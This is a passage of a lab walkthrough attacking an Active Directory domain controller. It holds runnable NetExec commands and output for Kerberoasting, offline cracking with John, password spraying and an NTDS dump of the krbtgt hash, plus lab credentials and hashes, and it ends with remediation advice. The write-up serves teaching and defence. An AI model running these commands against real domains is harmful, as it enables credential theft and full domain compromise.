**Objective:** Collect Active Directory data with BloodHound to map users, groups, sessions and possible attack paths to Domain Admin.

**Concept:** **BloodHound** collects information about an AD environment — users, groups, computers, sessions, group memberships, access rights — and turns it into a graph. You then ask questions like *"which accounts can reach Domain Admin, and how?"* NetExec has a built-in BloodHound collector (`--bloodhound --collection All`) that gathers everything in one run. It normally talks to the DC over **LDAPS** (LDAP over TLS, port 636) because the DC in this lab enforces LDAP signing.

> **LDAP signing** is a security setting that requires LDAP messages to be digitally signed, so an attacker cannot tamper with them in transit. When signing is **Enforced**, LDAP clients must use a connection/authentication method that satisfies the server policy (for example, signed SASL/Kerberos or an appropriately configured TLS connection). The exact transport choice depends on the client and server configuration.

**Command / Action:**

```bash
nxc ldap 10.1.159.205 -u 'mprice' -p '*martini*' --bloodhound --collection All --dns-server 10.1.159.205
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `nxc ldap` | NetExec's LDAP module. |
| `-u 'mprice' -p '*martini*'` | Authenticate as the low-privilege user. |
| `--bloodhound` | Run the BloodHound data collector. |
| `--collection All` | Collect every category: sessions, group memberships, ACLs, trusts, containers, local admins, RDP/PSRemote access, and more. |
| `--dns-server 10.1.159.205` | Use the DC itself as the DNS server, so domain names resolve correctly inside the lab. |

**Expected Behavior:** NetExec resolves the collection methods, successfully queries Active Directory, and writes a BloodHound `.zip` file for import into the BloodHound GUI.

**Observed Result:**

```text
[*] Windows 11 / Server 2025 Build 26100 (name:DC01)
    (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
[+] DRY.MARTINI.BARS\mprice:*martini*
Resolved collection methods: dcom, session, objectprops, rdp,
    localadmin, psremote, group, trusts, container, acl
[-] BloodHound collection failed: LDAPS socketOpenError -
    socket ssl wrapping error: [Errno 104] Connection reset by peer
```

**Technical Analysis:** The login itself worked (`[+]`), and NetExec resolved all ten collection methods. The failure happened at the next step: when it tried to wrap the LDAP connection in TLS (LDAPS, port 636), the connection was **reset by the peer** — error 104, `Connection reset by peer`. Two facts from the output itself explain why:

1. **`(signing:Enforced)`** — the server reports that LDAP signing is required.
2. **`(channel binding:No TLS cert)`** and the explicit **LDAPS socket error** show that the collection attempt could not complete its TLS-wrapped LDAP connection. Nmap also reported port 636 as `tcpwrapped` in Step 4; that is a useful clue, but it does not by itself prove why the connection was reset.

The screenshot does not reveal every internal transport decision made by NetExec, so the precise root cause cannot be confirmed from this evidence alone.

This is a **failed attempt**, and it is documented here as a failure — the lab was *not* completed with BloodHound data, and no BloodHound graph appears anywhere in this write-up. See Section 9 for the full troubleshooting discussion, including the fix that was *not* attempted in these screenshots (authenticate with Kerberos first, then collect).

**Next Step:** Do not get stuck on one tool. The Nmap results already gave us the domain and the DC's identity, and we have valid credentials — so pivot to the next enumeration technique that works with these credentials: **Kerberoasting**.

**Screenshot:**

![NetExec BloodHound collection attempt failing with an LDAPS socket error, connection reset by peer](screenshots/06-bloodhound-ldaps-error.png)

*Figure 6: BloodHound collection fails — `LDAPS socketOpenError, socket ssl wrapping error: [Errno 104] Connection reset by peer`. Authentication worked; the TLS-wrapped LDAP connection did not. LDAP signing is `Enforced` on this DC.*

---

### Step 7 — Kerberoasting the Service Account `ATHENA_SVC`

**Objective:** Request a Kerberos service ticket (TGS) for a service account and save its hash to a file for offline cracking.

**Concept:** See the Kerberoasting explanation in Section 4. In short: any authenticated domain user can ask the DC for a TGS ticket for any account that has an SPN. The ticket is encrypted with the service account's password hash, and the DC hands it over without checking whether you *should* have it — Kerberos was designed this way. You then crack the password offline, at your own speed, with no lockout risk.

**Command / Action:**

```bash
nxc ldap 10.1.159.205 -u 'mprice' -p '*martini*' --kerberoasting output.txt --dns-server 10.1.159.205
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `nxc ldap` | NetExec's LDAP module — it queries AD over LDAP to find Kerberoastable accounts. |
| `-u 'mprice' -p '*martini*'` | Authenticate as the low-privilege user. |
| `--kerberoasting output.txt` | Find accounts with SPNs, request their TGS tickets, and write the hashes to `output.txt`. |
| `--dns-server 10.1.159.205` | Use the DC as DNS so Kerberos names resolve. |

**Expected Behavior:** A list of Kerberoastable accounts, with one hash per account written to `output.txt`.

**Observed Result:**

```text
[*] Windows 11 / Server 2025 Build 26100 (name:DC01)
    (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
[+] DRY.MARTINI.BARS\mprice:*martini*
[*] Skipping disabled account: krbtgt
[*] Total of records returned: 1
[*] sAMAccountName: ATHENA_SVC, memberOf: [
      'CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS',
      'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS'],
    pwdLastSet: 2026-01-20 23:20:32.856622, lastLogon: <never>
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$d6b3c4a1ca91e632b489d032cecc918f$99bc0173d4105375b79f26fec94b00f988103713a4a6800864226ca703d069511b9c1638f3b9e7096bc5a027fc7cac429d627ee93da1e2d28836a761d8e4b168d18cd70f672e6b490cedcc3ed7381156617f3e8b04dff5bdb34098e482b818100a2277f93a172e9a056d4e3aea294a4006ed00d8bc037fe36ccb4d9fffc5703dd16ceb9127a35bfd9312f6d0191f4bd3fe3417f2876246563d632d132b2c... [hash continues — full value saved in output.txt]
```

A following `ls` confirms the files in the working directory:

```text
challenge_lab_martin.ovpn  output.txt
```

**Technical Analysis:** NetExec returned **one account record** for Kerberoasting: `ATHENA_SVC`. The screenshot also shows that `krbtgt` was skipped because it is disabled; it does not prove that no other accounts or SPNs exist beyond this returned result.

- **`ATHENA_SVC`** — a service account (the `_SVC` naming is the giveaway).
- **Member of `Remote Management Users` and `Remote Desktop Users`** — this account is *meant* to be able to use WinRM (port 5985, open since Step 4) and RDP (port 3389). That makes its password doubly valuable: it is not just a hash to crack, it is a login.
- **`pwdLastSet: 2026-01-20`** and **`lastLogon: <never>`** — the password is months old and the account has never logged on interactively. Service accounts are often like this: set once, forgotten, and never rotated.
- **`krbtgt` was skipped** by NetExec with the message `Skipping disabled account: krbtgt`. This is what the screenshot proves; it does not establish the account's SPN attributes. The KRBTGT hash was recovered later from the NTDS hash dump in Step 12.
- The hash type is **`$krb5tgs$23$`** — Kerberos 5 TGS, encryption type 23 (RC4-HMAC). Type 23 is the weakest Kerberos encryption still in common use, and it is very fast to crack offline. A strong password would still survive; a weak one will not.

> **🔐 About the hash shown above:** the TGS hash is over a thousand characters long. The beginning is reproduced exactly as visible in the screenshot; the remainder is marked as truncated. The authoritative, complete hash is in `output.txt` in the author's working directory. It is not reproduced in full here because a transcription error in a 1,000+ character value would be worse than an honest truncation — the crackable, meaningful result is the password in Step 8.

**Next Step:** Crack `output.txt` offline with John the Ripper and the `rockyou.txt` wordlist.

**Screenshot:**

![Kerberoasting with NetExec returning one account, ATHENA_SVC, and writing its Kerberos TGS hash to output.txt](screenshots/07-kerberoasting-athena-svc.png)

*Figure 7: Kerberoasting returns exactly one account — `ATHENA_SVC`, member of Remote Management Users and Remote Desktop Users. Its `$krb5tgs$23$` hash is written to `output.txt` (confirmed by the `ls` output below it).*

---

### Step 8 — Cracking the TGS Hash with John the Ripper

**Objective:** Recover the plaintext password of `ATHENA_SVC` by cracking its Kerberos ticket hash offline.

**Concept:** **John the Ripper** (`john`) is a password cracker. Given a hash and a **wordlist** — a file of candidate passwords — it hashes each candidate the same way and compares it to the target hash. A match means the password is found. **Offline cracking** matters: the guesses happen on your own machine, so the domain controller never sees them — no failed-login events, no lockout. `rockyou.txt` is the classic wordlist: ~14 million real passwords leaked in the 2009 RockYou breach, and still the first wordlist every tester tries, because people keep choosing the same weak passwords.

**Command / Action:**

```bash
john output.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `john` | John the Ripper, the password cracker. |
| `output.txt` | The file holding the Kerberos TGS hash from Step 7. |
| `--wordlist=/usr/share/wordlists/rockyou.txt` | Try every password in the rockyou wordlist (the standard Kali wordlist location). |

**Expected Behavior:** John loads 1 hash, tries wordlist entries at high speed, and — if the password is in the wordlist — prints it and reports `Session completed`.

**Observed Result:**

```text
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
1dirtymartini               (?)
1g 0:00:00:09 DONE (2026-12-01 15:51) 0.1008g/s 1312Kp/s 1312Kc/s 1312KC/s 1dog2c..1debomb
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Technical Analysis:** The password is **`1dirtymartini`** — cracked in **9 seconds**, at 1,312,000 candidate passwords per second, using 4 threads. Three things are worth understanding:

1. **The password was in `rockyou.txt`.** `1dirtymartini` is a themed, human-chosen password (a "dirty martini" is a cocktail — the lab's theme is a drinks company). It *looks* complex — 13 characters, letters and a digit — but because it is a recognisable phrase, it exists in a wordlist. Length alone does not save a password that is guessable.
2. **The `(?)` after the password** is John's way of saying the hash file contains no username field. The `$krb5tgs$` format stores the service name, not a login name, so John cannot attribute the crack to a user — it just prints the password and `(?)`. It is not an error.
3. **Speed matters:** etype 23 (RC4-HMAC) is fast to compute, which is why John reached 1.3 million guesses per second. A modern, slow hash would have been far slower to attack. The combination — weak password *and* fast hash type — is why this fell in 9 seconds.

**Next Step:** The password is only useful if it actually logs in. Validate it immediately against SMB as `ATHENA_SVC`.

**Screenshot:**

![John the Ripper cracking the Kerberos hash from output.txt with rockyou.txt, recovering the password 1dirtymartini in 9 seconds](screenshots/08-john-password-crack.png)

*Figure 8: John the Ripper cracks the TGS hash in 9 seconds using `rockyou.txt`. The recovered password is `1dirtymartini` — the `(?)` only means the hash file carries no username field.*

---

### Step 9 — Validating the Cracked Password as `ATHENA_SVC`

**Objective:** Prove the cracked password actually works by logging in to SMB as `ATHENA_SVC`, and re-check the share permissions with this stronger account.

**Concept:** A cracked password is only a *candidate* until it is tested. Validation matters for two reasons: the crack could theoretically be a false positive, and — more importantly — logging in tells you what the account can actually *do*. A service account that can read the same shares as a standard user is not progress; one that can reach administrative shares is.

**Command / Action:**

```bash
nxc smb 10.1.159.205 -u 'ATHENA_SVC' -p '1dirtymartini' --shares
```

**Command Breakdown:** Same structure as Step 5, with the new credentials: user `ATHENA_SVC`, password `1dirtymartini`, `--shares` to list shares and permissions.

**Expected Behavior:** `[+]` login success, followed by the share list.

**Observed Result:**

```text
[*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01)
    (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
[+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
[*] Enumerated shares
Share       Permissions     Remark
------      -----------     ------
ADMIN$                      Remote Admin
C$                          Default share
IPC$        READ            Remote IPC
NETLOGON    READ            Logon server share
notes       READ,WRITE
SYSVOL      READ            Logon server share
```

**Technical Analysis:** `[+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini` — the cracked password **works**. Kerberoasting has produced a valid domain login. The share list is identical to `mprice`'s: `ATHENA_SVC` still cannot use `ADMIN$` or `C$`, and `notes` is still `READ,WRITE`. So this account is not yet an administrator — but remember its group memberships from Step 7 (Remote Management Users, Remote Desktop Users): its value is **remote access** (WinRM on 5985, RDP on 3389), not share permissions. The screenshots do not show a WinRM or RDP login being attempted — the author moved on to enumerating users instead, which turned out to be the faster path.

**Next Step:** Enumerate the domain's users to see who else exists — and who might share this password.

**Screenshot:**

![NetExec SMB login as ATHENA_SVC with the cracked password 1dirtymartini, listing the same shares as before](screenshots/09-athena-svc-login-validation.png)

*Figure 9: The cracked password validates — `ATHENA_SVC` logs in successfully. Share permissions are unchanged from `mprice`, so this account is not yet an administrator.*

---

### Step 10 — Enumerating Domain Users

**Objective:** List all local/domain users on the DC, with their password-change dates, to build a target list for the next step.

**Concept:** **User enumeration** is listing the accounts that exist. You need this list before you can spray a password (Step 11), because spraying means trying one password against *every* user — and you cannot try users you do not know exist. The `--users` output also includes `Last PW Set` dates, which hint at which accounts are active, stale or related to each other.

**Command / Action:**

```bash
nxc smb 10.1.159.205 -u 'ATHENA_SVC' -p '1dirtymartini' --users
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `nxc smb ... -u 'ATHENA_SVC' -p '1dirtymartini'` | Authenticate as the service account. |
| `--users` | Enumerate the users on the target and show their details. |

**Expected Behavior:** A table of users with last-password-set dates, bad-password counts and descriptions.

**Observed Result:**

```text
[*] Enumerated 6 local users: DRY
Username        -Last PW Set-      -BadPW- -Description-
Administrator   2026-01-12 16:00:19  0      Built-in account for administering the computer/domain
Guest           <never>              0      Built-in account for guest access to the computer/domain
krbtgt          2026-01-17 01:19:20  0      Key Distribution Center Service Account
mprice          2026-01-17 16:40:55  0
athena.t0       2026-01-20 18:20:44  0
ATHENA_SVC      2026-01-20 18:20:32  0
```

**Technical Analysis:** Six accounts, and the dates tell a story:

| Account | What it is | Notable |
|---|---|---|
| `Administrator` | Built-in domain admin | Password set 2026-01-12; not our target — we never obtain it, and never need to. |
| `Guest` | Built-in guest account | The anomalous Step 11 output maps the literal `users.txt` value to Guest; the screenshot does not establish the initial foothold method. |
| `krbtgt` | Key Distribution Center service account | Password set 2026-01-17. This is the final objective (Step 12). |
| `mprice` | Standard user | Our starting account. |
| `athena.t0` | Personal account | Password set **2026-01-20 18:20:44**. |
| `ATHENA_SVC` | Service account | Password set **2026-01-20 18:20:32** — **12 seconds before `athena.t0`**. |

The last two rows are the giveaway: `ATHENA_SVC` and `athena.t0` were created (or had passwords set) **12 seconds apart**. In Active Directory labs — and in real companies — a personal account and its matching service account are often created together, by the same person, at the same time. And people who create two accounts at once often give them **the same password**. That is a hypothesis at this point, not a fact — but it is a hypothesis worth testing immediately, because testing it costs one login attempt.

**Next Step:** Spray the cracked password `1dirtymartini` across the enumerated users and see if it opens any other account — especially `athena.t0`.

**Screenshot:**

![NetExec user enumeration showing 6 users, including athena.t0 and ATHENA_SVC with password dates 12 seconds apart](screenshots/10-domain-user-enumeration.png)

*Figure 10: Six users enumerated. `ATHENA_SVC` (18:20:32) and `athena.t0` (18:20:44) had passwords set 12 seconds apart on 2026-01-20 — a strong hint they may share a password.*

---

### Step 11 — Password Spraying the Cracked Password ⚠️ PARTIALLY UNCLEAR

**Objective:** Try the cracked password `1dirtymartini` against a list of usernames, to find out whether any other account reuses it.

**Concept:** See the password-spraying explanation in Section 4. The NetExec flag `--continue-on-success` tells the tool to **keep trying other users even after one login succeeds** — normally a spray stops at the first hit, but here we want *every* account that shares the password, not just the first one.

**Command / Action:**

```bash
nxc smb 10.1.159.205 -u users.txt -p '1dirtymartini' --continue-on-success --dns-server 10.1.159.205
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `-u users.txt` | The username input — intended to be a **file** containing the usernames from Step 10. |
| `-p '1dirtymartini'` | The single password to try against every user. |
| `--continue-on-success` | Do not stop after the first successful login; test all users. |
| `--dns-server 10.1.159.205` | Use the DC as DNS. |

**Expected Behavior:** One login attempt per user in the file, with a `[+]` line for every account where the password works.

**Observed Result:**

```text
[*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01)
    (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
[+] DRY.MARTINI.BARS\users.txt:1dirtymartini (guest)
```

**Technical Analysis — read this carefully, because this step is genuinely ambiguous:**

The visible output shows exactly **one** result, and it is strange: the "username" that succeeded is the literal string **`users.txt`**, authenticated as **guest**. That is not a real user account. The most likely explanation is that NetExec treated `users.txt` as a **literal username** rather than reading it as a file (for example, if the file did not exist in the working directory, or the tool was not told it was a file) — and because this domain allows guest fallback, the unknown username was mapped to the **Guest** account, producing a `[+]` that means almost nothing.

Two things are therefore **not established by this screenshot**:

1. Whether the spray actually tested `athena.t0`, `Administrator`, `mprice` or anyone else — no per-user results are visible.
2. Whether the command had finished — the screenshot shows no shell prompt after the output, so it may have been captured mid-run.

**What is established:** the very next step (Step 12) logs in successfully as `athena.t0` with the same password `1dirtymartini`. So password reuse *was* confirmed — but the confirmation visible in the evidence is the **direct login in Step 12**, not this spray output. This write-up does not claim the spray found it.

**Lesson learned:** before spraying from a file, verify the file exists and is being read as a list (`ls users.txt`, `cat users.txt`), and watch for a literal filename appearing as a "username" in the output — that is the tell-tale sign the tool did not parse your file. A one-line result that looks too odd to be real usually is.

**Next Step:** Test the hypothesis directly — log in as `athena.t0` with `1dirtymartini`.

**Screenshot:**

![NetExec password spray using users.txt, showing only a single odd result for the literal username users.txt authenticated as guest](screenshots/11-password-spray-inconclusive.png)

*Figure 11: Password spray with `-u users.txt`. The only visible result is the literal string `users.txt` logging in as guest — the user list was not visibly processed. Treat this as an inconclusive attempt (see analysis above).*

---

### Step 12 — Privilege Escalation & NTDS Dump: Recovering the KRBTGT Hash 🎯

**Objective:** Log in as `athena.t0`, use its privileges to dump the domain database (NTDS), and extract the **KRBTGT hash** — the lab's final objective.

**Concept:** This step combines two ideas from Section 4. First, **password reuse**: `athena.t0` is a personal account whose password was set 12 seconds after the service account's (Step 10), and the direct login succeeds with the same password. Second, **NTDS hash extraction**: NetExec's `--ntds` option requests hashes from the domain controller, while `--user krbtgt` limits the result to the KRBTGT account. NetExec supports different retrieval backends; this screenshot does not identify which one was used. The `(Pwn3d!)` marker indicates that NetExec detected administrative access over SMB, and the output immediately afterward confirms that the KRBTGT hash was returned.

**Command / Action:**

```bash
nxc smb 10.1.159.205 -u 'athena.t0' -p '1dirtymartini' --ntds --user krbtgt
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `-u 'athena.t0' -p '1dirtymartini'` | Authenticate as the personal account, reusing the cracked service-account password. |
| `--ntds` | Request NTDS credential-hash extraction from the domain controller; the screenshot does not identify the retrieval backend. |
| `--user krbtgt` | Dump **only** the `krbtgt` account, instead of the whole database. |

**Expected Behavior:** A successful admin login (`Pwn3d!`), then the krbtgt hash, then a note of where the dump was saved.

**Observed Result:**

```text
[*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01)
    (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
[+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
[*] Dumping the NTDS, this could take a while so go grab a redbull...
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22cbc290e07668629c8d0812662a9c51:::
[+] Dumped 1 NTDS hashes to /home/goraya000/.nxc/logs/ntds_DC01_10.1.159.205_2026-12-01_155517.ntds
    of which 1 were added to the database
[*] To extract only enabled accounts from the output file, run the following command:
[*] grep -iv disabled /home/goraya000/.nxc/logs/ntds_DC01_10.1.159.205_2026-12-01_155517.ntds | cut -d ':' -f1
```

**Technical Analysis:** Every part of this output matters:

- **`[+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)`** — the password-reuse hypothesis is confirmed, and NetExec flags the account as having administrative access on the DC. This is the privilege-escalation moment of the lab: a service-account password just opened a privileged personal account.
- **`krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22cbc290e07668629c8d0812662a9c51:::`** — the dump result, in standard NTDS format (`username:RID:LM hash:NT hash:::`):
  - **RID 502** — the well-known relative identifier for the KRBTGT account (500 = Administrator, 501 = Guest, 502 = KRBTGT).
  - **LM hash `aad3b435b51404eeaad3b435b51404ee`** — the "empty" LM hash. LM is the ancient, broken LanMan hash; a value of all `aad3b435...` means no LM hash is stored. Expected and healthy.
  - **NT hash `22cbc290e07668629c8d0812662a9c51`** — **this is the lab's answer**: the KRBTGT NT hash.
- **Dump saved to** `/home/goraya000/.nxc/logs/ntds_DC01_10.1.159.205_2026-12-01_155517.ntds` — 1 hash dumped, 1 added to NetExec's local database. The suggested `grep -iv disabled … | cut -d ':' -f1` command is NetExec's standard tip for listing enabled accounts from a larger dump; with a single-user dump it is not needed.
- Note what was **not** shown or needed in the captured workflow: no desktop logon, RDP session, or WinRM shell. The target returned the requested KRBTGT hash through NetExec over the network; the screenshot does not identify the internal NTDS retrieval backend.

**Next Step:** None — this is the final objective. Record the result, save the evidence, and write up the findings (this document).

**Screenshot:**

![NetExec NTDS dump as athena.t0 recovering the krbtgt hash 22cbc290e07668629c8d0812662a9c51](screenshots/12-ntds-krbtgt-hash.png)

*Figure 12: NTDS dump as `athena.t0` — login succeeds with `(Pwn3d!)`, and the dump returns the KRBTGT hash: `krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22cbc290e07668629c8d0812662a9c51:::`. Objective complete.*

> **📋 Duplicate file note:** the source ZIP also contained `Screenshot From 2026-12-01 17-24-46 (Copy).png`, which is **byte-identical** to Figure 12 (same SHA-256). It shows no separate step and has therefore been omitted from the GitHub-ready package.

---

## 8. Important Findings and Evidence

### 8.1 Target profile (established by scanning)

| Finding | Evidence |
|---|---|
| Target is a Windows domain controller | DNS 53, Kerberos 88, LDAP 389/636, GC 3268/3269, SMB 445, RDP 3389, WinRM 5985 |
| Hostname `DC01`, domain `DRY.MARTINI.BARS` | Nmap LDAP banner + RDP certificate + RDP NTLM info |
| OS identification | Nmap reports Windows and product version `10.0.26100`; NetExec labels it Windows 11 / Server 2025 Build 26100 x64. The exact Windows edition is not independently established. |
| 987 TCP ports filtered | Nmap — minimal attack surface outside the DC services |
| RDP certificate valid 2026-11-30 → 2027-06-01 | Nmap `ssl-cert` script |
| SMB signing enabled but not required | Nmap `smb2-security-mode` (3.1.1) |
| SMBv1 disabled; null authentication allowed | NetExec banner on every run: `(SMBv1:None) (Null Auth:True)` |

### 8.2 Credentials and accounts

| Account | Password / hash | How obtained | Privilege |
|---|---|---|---|
| `mprice` | `*martini*` | Used from Step 5 onward; **source not shown in screenshots** (see Step 4 note) | Standard domain user |
| `ATHENA_SVC` | `1dirtymartini` | Kerberoasting (Step 7) + John + rockyou.txt (Step 8) | Service account; Remote Management Users, Remote Desktop Users |
| `athena.t0` | `1dirtymartini` (reused) | Direct login test (Step 12) — password reuse | Privileged — NetExec `(Pwn3d!)`, can dump NTDS |
| `krbtgt` | NT hash `22cbc290e07668629c8d0812662a9c51` | NTDS dump (Step 12) | The KRBTGT account — key to the domain |
| Guest | — | Built-in account; appears in the anomalous Step 11 result | Guest |

### 8.3 The attack chain, in one table

| # | Stage | Technique | Result |
|---|---|---|---|
| 1 | Access | OpenVPN | Tunnel up, `10.200.128.34/16` |
| 2 | Recon | Ping | Host up, 0% loss; TTL 126 is consistent with an initial TTL of 128 but is not definitive OS proof |
| 3 | Recon | Nmap `-sV -sC` | 13 open ports; DC + domain identified |
| 4 | Enumeration | `nxc smb --shares` (mprice) | `notes` share READ,WRITE; standard DC shares |
| 5 | Enumeration | `nxc ldap --bloodhound` | **Failed** — LDAPS reset (see Section 9) |
| 6 | Exploitation | Kerberoasting | `ATHENA_SVC` TGS hash (`$krb5tgs$23$`) |
| 7 | Exploitation | John + rockyou.txt | Password `1dirtymartini` in 9 seconds |
| 8 | Validation | `nxc smb --shares` (ATHENA_SVC) | Login works; shares unchanged |
| 9 | Enumeration | `nxc smb --users` | 6 users; `ATHENA_SVC`/`athena.t0` passwords set 12 s apart |
| 10 | Exploitation | Password spray | Inconclusive in screenshot (see Section 9) |
| 11 | Privilege escalation | Login as `athena.t0` + `--ntds --user krbtgt` | **KRBTGT NT hash recovered** |

### 8.4 Key evidence files

| File | Contents |
|---|---|
| `challenge_lab_martin.ovpn` | OpenVPN configuration for the lab |
| `output.txt` | The full `$krb5tgs$23$` hash for `ATHENA_SVC` (Step 7) |
| `/home/goraya000/.nxc/logs/ntds_DC01_10.1.159.205_2026-12-01_155517.ntds` | The dumped krbtgt hash (Step 12) |
| `screenshots/` (this write-up) | All 13 screenshots from the lab session (12 unique + 1 identical duplicate) |

---

## 9. Troubleshooting and Failed Attempts

Honest write-ups include the failures. This lab had two: one clear failure and one inconclusive attempt.

### 9.1 ❌ FAILED — BloodHound collection over LDAPS (Step 6)

**What was attempted:** `nxc ldap … --bloodhound --collection All` as `mprice`.

**What happened:** Authentication succeeded, collection methods resolved, then:

```text
[-] BloodHound collection failed: LDAPS socketOpenError -
    socket ssl wrapping error: [Errno 104] Connection reset by peer
```

**Possible reason (not conclusively established):** the output reports LDAP signing as enforced, NetExec reports `(channel binding:No TLS cert)`, and its LDAPS socket operation ends with a connection reset. Nmap also reported port 636 as `tcpwrapped`. These observations are consistent with a TLS/LDAPS negotiation problem, but they do not establish the exact root cause or prove that the LDAPS service is generally unavailable.

**How it was resolved in this lab:** it was not retried — the author pivoted to Kerberoasting, which does not need BloodHound, and completed the lab without it.

**Possible fixes (not attempted in these screenshots — labelled as unverified here):**

1. **Authenticate with Kerberos first, then collect.** Get a TGT for `mprice` (e.g. with Impacket's `getTGT.py`), export it, and run the collector with Kerberos authentication — Kerberos binds are inherently signed, so they satisfy the signing requirement without LDAPS. Public write-ups of this same lab document exactly this workaround for this exact failure.
2. **Collect over plain LDAP with signing** (if the tool supports signing the LDAP bind instead of wrapping it in TLS).
3. **Use a different collector** (BloodHound-CE collector, RustHound) with Kerberos authentication.

**Lesson learned:** when a tool fails, read the *whole* error and the *context lines around it*. Here, `signing:Enforced`, `No TLS cert`, and port 636 being `tcpwrapped` are useful clues, but the exact cause remains unconfirmed. A failed tool is not a failed engagement: know your alternative paths before you need them.

### 9.2 ⚠️ INCONCLUSIVE — Password spray with `-u users.txt` (Step 11)

**What was attempted:** `nxc smb … -u users.txt -p '1dirtymartini' --continue-on-success`.

**What happened:** the only visible output was `[+] DRY.MARTINI.BARS\users.txt:1dirtymartini (guest)` — the literal string `users.txt` as a username, mapped to Guest. No per-user results are visible, and the screenshot shows no shell prompt, so the run may have been captured mid-flight.

**Possible reason:** NetExec treated `users.txt` as a literal username instead of reading it as a file (for example, if the file did not exist in the working directory), and the domain's guest fallback turned the unknown username into a Guest login.

**How it was resolved:** the hypothesis behind the spray — that `athena.t0` shares the password — was tested directly in Step 12, and the login succeeded. The reuse was therefore confirmed by direct login, **not** by this spray.

**Lesson learned:** before spraying from a file, run `ls users.txt` and `cat users.txt` to confirm the file exists and contains what you think it does. If a filename appears as a "username" in your output, the tool did not parse your file — stop and check, instead of assuming the spray ran.

### 9.3 What was NOT a failure

- **The OpenVPN `--persist-key` warning** (Step 1) is a harmless deprecation notice, not an error.
- **Nmap's "1 service unrecognized" note** (Step 4, port 3389 fingerprint) is cosmetic — Nmap simply did not recognise one banner. It did not affect any finding.
- **The `ssl-date` note** ("TLS randomness does not represent time", Step 4) is an Nmap observation about the RDP certificate, not a problem with the scan.
- **John's `(?)`** after the cracked password (Step 8) is not an error — it means the hash file has no username field.

---

## 10. Final Result / Lab Completion

**✅ Lab complete. The primary objective was achieved.**

| Question | Answer (from the screenshots) |
|---|---|
| What is the KRBTGT NT hash? | **`22cbc290e07668629c8d0812662a9c51`** |
| Full NTDS line | `krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22cbc290e07668629c8d0812662a9c51:::` |
| How was it obtained? | NTDS dump (`nxc smb --ntds --user krbtgt`) as `athena.t0`, using the reused password `1dirtymartini` |
| Dump file | `/home/goraya000/.nxc/logs/ntds_DC01_10.1.159.205_2026-12-01_155517.ntds` (1 hash) |

The screenshot-evidenced attack chain, in one sentence: **valid low-privilege credentials → Kerberoasting of a service account → offline cracking in 9 seconds → confirmed password reuse into a privileged account → NTDS hash dump returning the KRBTGT hash.** The screenshots do not show a Golden Ticket being created or used.

### Impact — what this would mean in a real network

If this were a real company rather than a lab, the findings would be rated as follows:

| Finding | Severity | Why |
|---|---|---|
| KRBTGT hash compromised | **Critical** | Golden Tickets can be forged for any user, including Domain Admin, until the KRBTGT password is rotated twice. |
| Service account password in a wordlist (`1dirtymartini`) | **High** | Cracked offline in 9 seconds; the account also has remote-management rights. |
| Password reuse between service and personal accounts | **High** | One crack compromised two accounts, including a privileged one. |
| Null-authentication indicator and writable custom share | **Medium** | NetExec reported `Null Auth:True`, and the authenticated `mprice` session had `READ,WRITE` on `notes`. The exact guest-to-credential discovery step is not shown in the screenshots. |
| BloodHound/LDAPS collection attempt failed | **Low (tooling/diagnostic)** | The capture shows an LDAPS socket reset during collection. The exact cause and broader effect on LDAPS availability were not established. |

**Remediation (what the "company" should do):**

1. **Rotate the KRBTGT password twice** (the standard Microsoft procedure after a compromise).
2. **Reset the passwords** of `ATHENA_SVC`, `athena.t0` and `mprice` — to long, random, unique values.
3. **Service accounts:** 25+ character randomly generated passwords, never in any wordlist, rotated regularly; consider Group Managed Service Accounts (gMSAs) so passwords are managed by AD itself.
4. **Ban password reuse** between service accounts and personal accounts, technically (different policies) and by policy.
5. **Remove guest/null SMB access** and review the `notes` share — a custom share with `READ,WRITE` for standard users on a domain controller has no business existing.
6. **Validate LDAPS configuration** (certificate, listener, TLS negotiation, and client compatibility) and confirm that approved LDAP clients can connect while signing requirements remain enforced. The screenshots do not prove that a missing certificate is the sole cause.
7. **Monitor** for Kerberoasting (unusual TGS requests, especially RC4/etype 23), suspicious directory-replication requests from non-DC accounts, and password spraying.

---

## 11. Key Takeaways and Lessons Learned

1. **Enumeration is the attack.** The Nmap scan alone gave the domain name, the hostname, the OS and the whole attack surface. The `--users` output gave the password-reuse hypothesis. Almost every breakthrough in this lab was reading output carefully, not running an exotic exploit.
2. **Kerberoasting is quiet and fast.** The ticket was requested like any normal user request, and the password fell in 9 seconds — because the password was a recognisable phrase and the encryption type (RC4, etype 23) is fast to crack.
3. **A "strong-looking" password can still be weak.** `1dirtymartini` is 13 characters with letters and a digit — but it is a phrase, and phrases live in wordlists. Randomness beats complexity theatre.
